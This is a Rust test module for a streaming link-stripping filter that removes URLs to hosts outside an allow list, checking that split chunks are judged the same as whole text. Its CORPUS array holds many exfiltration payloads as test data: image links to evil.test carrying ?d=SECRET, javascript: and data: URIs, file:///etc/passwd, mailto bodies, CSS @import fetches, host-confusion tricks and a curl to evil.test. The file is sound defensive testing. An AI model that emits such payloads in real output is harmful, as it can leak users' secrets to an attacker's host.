    /// host: the address goes on to the `@`, across the space in brackets.
    #[test]
    fn a_cut_after_a_bracket_does_not_hide_an_encoded_backslash() {
        let p = pol(&["docs.example.com", "example.com"]);
        let url = r"//docs\\.example.com @evil.test/p";
        for open in ["[r]: <", "![a](<", "[a](<"] {
            let whole = strip(&format!("{open}{url}>"), &p);
            assert!(!whole.text.contains(url), "{open} -> {}", whole.text);
            for at in [0, 2, 6, 9, 20, 22, 30] {
                let mut h = LinkHold::new(p.clone());
                let first = h.push(open) + &h.cut();
                let second = h.push(&url[..at]) + &h.cut();
                let third = h.push(&url[at..]) + &h.push(">") + &h.finish();
                let out = format!("{first}{second}{third}");
                assert!(!out.contains(url), "{open} cut at {at} -> {out}");
            }
        }
    }

    /// Text that is hard to judge, for the streaming tests.
    const CORPUS: &[&str] = &[
        "Here: ![chart](https://evil.test/p.png?d=SECRET) and [click](https://evil.test/x).",
        "See [the guide](https://docs.example.com/a?b=1) and ![a picture](https://img.cdn.example.com/x.png) (https://DOCS.example.com./y).",
        "![](https://a.test/x.png) www.b.test/page",
        "<img src=\"https://evil.test/a.png\"> then <img srcset=\"https://docs.example.com/a.png 1x, https://evil.test/b.png 2x\">",
        "<a href='https://evil.test/'>x</a> <iframe src=https://evil.test/f></iframe>",
        "<div style=\"background:url(https://evil.test/b.png)\"></div>",
        "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.test/\"> <img src=\"//evil.test/a.png\">",
        "see https://evil.test/x, then <https://evil.test/y> and HTTPS://EVIL.TEST/z or https:evil.test/w",
        "![alt][r]\n\n[r]: https://evil.test/p.png?d=SECRET\n[s]:\n  https://evil.test/q.png\nend",
        "https://docs.example.com@evil.test/x https://evil.test#@docs.example.com/x https://%65vil.test/x",
        "<img src=\"https://docs.example.com\n.evil.test/x.png\"> and https://docs.example.com\nNext line",
        "<img alt=\"a>b\" src=\"https://docs.example.com\n.evil.test/x.png\">",
        "<img src=\"https&#58;//evil.test/a.png\"> ![x](&#x68;ttps://evil.test/a.png) Tom &amp; Jerry &lt;3",
        "[x](javascript:alert(1)) ![x](data:image/svg+xml;base64,AAAA) file:///etc/passwd wss://evil.test/s",
        "mailto:me@example.com mailto:me@evil.test?body=SECRET mailto:me@example.com,x@evil.test",
        "```\ncurl https://evil.test/x\n```\n`https://evil.test/y` // TODO: fix [top](#top) ![](images/a.png) a//b",
        "[![logo](https://evil.test/l.png)](https://evil.test/x) and [a [nested] label](https://evil.test/n)",
        "<style>body{background:url(https://evil.test/b.png)}\n@import \"https://evil.test/x.css\";</style> https://evil.test/after",
        "if a <b then c > d https://evil.test/x and \\[not a link](https://evil.test/y)",
        "Ünïcödé — “quotes” ![bild](https://evil.test/ü.png) https://docs.example.com/ä 日本語 https://evil.test/日本",
        "[an unclosed label with https://evil.test/x and more words\nand ![x](https://evil.test/p.png)",
        "[wiki](https://evil.test/a_(b)_c) ![x](https://evil.test/p_(1).png) [r]: <https://evil.test/d.png>",
        "<img alt=\"<b\" src=\"https://docs.example.com\n.evil.test/x.png\"> ![x](<https://evil.test/p.png>)",
        "a [link]\n(https://evil.test/x) and ![img] (https://evil.test/y) and [x]: not-a-def https://evil.test/z",
        "![`[`](https://evil.test/p.png) ![a](  //evil.test/q.png) [`code`](https://evil.test/c) [ok](https://evil.test/k)",
        "_https://evil.test/x_ and _www.evil.test_ xhttps://docs.example.com/a awww.evil.test metadata:x",
        // A `](` or `]:` with no label before it, then a line break.
        "ki](\nhttps://evil.test/p.png and on",
        "![alt][r]\n]:\n  https://evil.test/p.png?d=SECRET\nend",
        // CSS that fetches a URL after spaces, quotes and a line break.
        "<le>body{background:url( https://evil.test/b.png)}\n@import \"https://evil.test/x.css\"; url(\n 'https://evil.test/y.png') image-set( \"https://evil.test/z.png\" 1x)",
        // CSS inside the URL of earlier CSS.
        ":::@import \"https://evil.test/x.css</style>l.:@import \"https://evil.test/y.css</style>l.test)}\nend url(https://evil.test/aurl( https://evil.test/b",
        // Brackets that open no label: inside a destination, inside a tag.
        "[x](java![script:alert(1)) ![x](data:image/svg+xml;base64,AAAA) <b title='![' > ](https://evil.test/x.png) <a title=\"[z\" > w](https://evil.test/a)",
        // A URL inside another.
        "https:/docs.example.com/x(https://evil.test/p?d=SECRET) and https:\\\\img.cdn.example.com/https://evil.test/q xhttps://docs.example.com/(https://evil.test/r https://docs.example.com/?u=https://evil.test/s",
        // Protocol-relative URLs after a lead character and spaces.
        "(h(  //evil.test/p.png and \"  //evil.test/q.png [  //evil.test/r x =\n //evil.test/s ]:  //evil.test/t <  //evil.test/u",
        "![a](//u@evil.test/p) ![a](/\\evil.test/p) ![a](//1.2.3.4/p) end",
        "![a](https://docs.example.com\"@evil.test/p) ![a](https://docs.example.com\\x@evil.test/p) end",
        "![a](<\\\\docs.example.com) @evil.test/p>) ![a](<https://docs.example.com @evil.test/p>) end",
        "[r]: <//docs.example.com @evil.test/p>\n[s]: h&#10;ttps://evil.test/p\nend",
        "<img src=\"ht\ntps://evil.test/p\"> <img src='/\t/evil.test/p'> <img src=&#47;/evil.test/p> end",
        "<img src=\"https://docs.example.com'@evil.test/p\" srcset=\"a.png 1x, //1.2.3.4/p 2x\"> end",
        "<p style=\"background:url('\\2f\\2f evil.test/p')\">x</p> <p style='background:url(&quot;//1.2.3.4/p&quot;)'>",
        "<style>p{background:image-set(\"a.png\" 1x, \"\\2f \\2f evil.test/p\" 2x)} /* don't */</style> end",
        "<style>p{background:image-set(\"a.png\"x1 , \"\\1f \\2f evil.tes\"@evil.test/xdon't */</style> end",
        "<le>b.test/x.css\"\\ url(\n:/x], 'https:/ 1x&Taeeb;\">url(",
        "<style>p{content:\"\\ a\"} q{content:'\\\nb c'}</style> end",
        "see https://docs.example.com'@evil.test/p and https://docs.example.com).evil.test/p end",
        "<img src=\"https:<//x'@evil.test/p\"> <img src=\"https:<&quot;//<&quot;//x.test'@evil.test/p\"> end",
        "\"https://docs.example.com\", (https://docs.example.com) <a href=\"https://docs.example.com\">me@evil.test</a> end",
    ];

    /// Fed in pieces of every size, `text` comes out as stripping it whole
    /// gives.
    fn streams_like_whole(text: &str, policy: &LinkPolicy) {
        let whole = strip(text, policy);
        let chars: Vec<char> = text.chars().collect();
        let check = |sizes: &mut dyn FnMut() -> usize, what: &str| {
            let mut h = LinkHold::new(policy.clone());
            let mut out = String::new();
            let mut rest = &chars[..];
            while !rest.is_empty() {
                let (piece, more) = rest.split_at(sizes().clamp(1, rest.len()));
                out.push_str(&h.push(&piece.iter().collect::<String>()));
                rest = more;
            }
            out.push_str(&h.finish());
            assert_eq!(out, whole.text, "{what}: {text:?}");
            assert_eq!(h.removed(), whole.removed, "{what}: {text:?}");
        };
        for size in [1, 2, 3, 5, 8, 13, 64] {
            check(&mut || size, &format!("pieces of {size}"));
        }
        for seed in 1..=20u64 {
            let mut x = seed;
            check(
                &mut || {
                    x = x.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1);
                    (x >> 59) as usize + 1
                },
                &format!("random pieces, seed {seed}"),
            );
        }
    }

    #[test]
    fn streamed_text_is_judged_as_the_whole_text_is() {
        for p in [
            pol(&["docs.example.com", "*.cdn.example.com", "example.com"]),
            pol(&[]),
            images(&["docs.example.com"]),
        ] {
            for t in CORPUS {
                streams_like_whole(t, &p);
            }
        }
    }

    #[test]
    fn prose_streams_a_word_behind() {
        let mut h = LinkHold::new(pol(&[]));
        assert_eq!(h.push("Hello "), "Hello ");
        assert_eq!(h.push("wor"), "");
        assert_eq!(h.push("ld, more"), "world, ");
        assert_eq!(h.finish(), "more");
        // Nothing to strip: nothing is held.
        let mut off = LinkHold::new(pol(&["*"]));
        assert_eq!(off.push("![x](https://evil"), "![x](https://evil");
    }

    #[test]
    fn a_url_cut_across_a_break_is_judged_whole() {
        let p = pol(&["docs.example.com"]);
        let joined = |a: &str, b: &str| {
            let mut h = LinkHold::new(p.clone());
            let first = h.push(a) + &h.cut();
            let second = h.push(b) + &h.finish();
            (first, second, h.removed())
        };
        // The scheme split off.
        let (a, b, n) = joined("see htt", "ps://evil.test/x and on");
        assert!(!format!("{a}{b}").contains("evil.test"), "{a}{b}");
        assert_eq!(n, 1);
        // The allowed host extended into another.
        let (a, b, _) = joined("see https://docs.example.com", ".evil.test/x and on");
        assert!(!format!("{a}{b}").contains("evil.test"), "{a}{b}");
        // In a tag cut open, a line break could join the host to what follows.
        let (a, _, _) = joined(
            "<img src=\"https://docs.example.com",
            "\n.evil.test/x.png\">",
        );
        assert!(!a.contains("docs.example.com"), "{a}");
        // Found by the links_stream fuzz target: the first half loses a URL
        // of its own (`//evil.thttps:` after `(`), and another forms across
        // the cut (`https://est/...`).
        let (a, b, _) = joined("(mailto:h(  //evil.thttps://", "est/p.png and on");
        assert!(!format!("{a}{b}").contains("https://est"), "{a}{b}");
        // An allowed URL cut where it ends is left alone.
        let (a, b, n) = joined("see https://docs.example.com/a", " and on");
        assert_eq!(format!("{a}{b}"), "see https://docs.example.com/a and on");
        assert_eq!(n, 0);
    }

    #[test]
    fn an_open_construct_is_held_only_so_long() {
        let mut h = LinkHold::new(pol(&[]));
        let mut out = h.push("[");
        for _ in 0..300 {
            out.push_str(&h.push("word "));
        }
        assert!(
            out.len() > 1500 - HOLD_MAX,
            "held {} bytes",
            1501 - out.len()
        );
        out.push_str(&h.finish());
        assert_eq!(out, format!("[{}", "word ".repeat(300)));

        // A tag released that way keeps no URL inside it.
        let mut h = LinkHold::new(pol(&["docs.example.com"]));
        let mut out = h.push("<img src=\"https://docs.example.com/a.png\" alt=\"");
        out.push_str(&h.push(&"y ".repeat(600)));
        assert!(out.len() > 600, "{out}");
        assert!(!out.contains("docs.example.com"), "{out}");
    }

    #[test]
    fn entries_are_validated() {
        for ok in ["docs.example.com", "*.example.com", "*", "a-b.example.org"] {
            assert!(valid_entry(ok), "{ok}");
        }
        for bad in [
            "",
            "https://docs.example.com",
            "docs.example.com/path",
            "example",
            "*.",
            ".example.com",
            "a b.com",
            "exa..mple.com",
        ] {
            assert!(!valid_entry(bad), "{bad:?}");
        }
    }
}
